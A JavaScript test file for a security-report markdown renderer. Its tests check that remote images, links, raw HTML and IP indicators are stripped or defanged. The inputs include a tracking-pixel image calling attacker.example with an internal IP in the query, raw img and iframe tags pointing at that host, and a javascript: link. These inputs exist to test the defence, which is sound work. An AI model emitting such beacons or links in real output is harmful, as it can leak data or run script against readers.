import assert from "node:assert/strict";
import test from "node:test";

import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";

import { reportDisallowedElements, reportMarkdownComponents } from "../src/reportMarkdownOptions.js";
import { defangReportText } from "../src/defangReport.js";

const render = (markdown) => renderToStaticMarkup(createElement(ReactMarkdown, {
  remarkPlugins: [remarkGfm],
  components: reportMarkdownComponents,
  disallowedElements: reportDisallowedElements,
}, defangReportText(markdown)));

test("report markdown never emits an element that fetches a remote image", () => {
  const html = render("Beacon ![exfil](http://attacker.example/pixel.png?host=10.1.2.3) seen.\n\n![](https://attacker.example/a.gif)");
  assert.equal(html.includes("<img"), false);
  assert.equal(html.includes("src="), false);
  assert.equal(html.includes("attacker.example"), false);
  assert.match(html, /\[image omitted: exfil\]/);
  assert.match(html, /\[image omitted\]/);
});

test("report links and bare indicators render as defanged, non-clickable text", () => {
  const html = render("See [vendor advisory](https://example.org/advisory), https://example.net/auto and 8.8.8.8.");
  assert.equal(html.includes("<a "), false);
  assert.match(html, /example\[\.\]net/);
  assert.match(html, /8\[\.\]8\[\.\]8\[\.\]8/);
  assert.equal(render("[x](javascript:alert(1))").includes("javascript:"), false);
});

test("compressed IPv6 indicators are defanged before report rendering", () => {
  const html = render("Loopback ::1, network 2001:db8::, and host 2001:db8::1.");
  assert.match(html, /\[:\]\[:\]1/);
  assert.match(html, /2001\[:\]db8\[:\]\[:\]/);
  assert.match(html, /2001\[:\]db8\[:\]\[:\]1\./);
});

test("raw HTML in the report is not rendered as markup", () => {
  const html = render('<img src="http://attacker.example/x.png"> <iframe src="http://attacker.example"></iframe>\n\n| a | b |\n|---|---|\n| 1 | 2 |');
  assert.equal(html.includes("<img"), false);
  assert.equal(html.includes("<iframe"), false);
  assert.match(html, /<table>/);
});
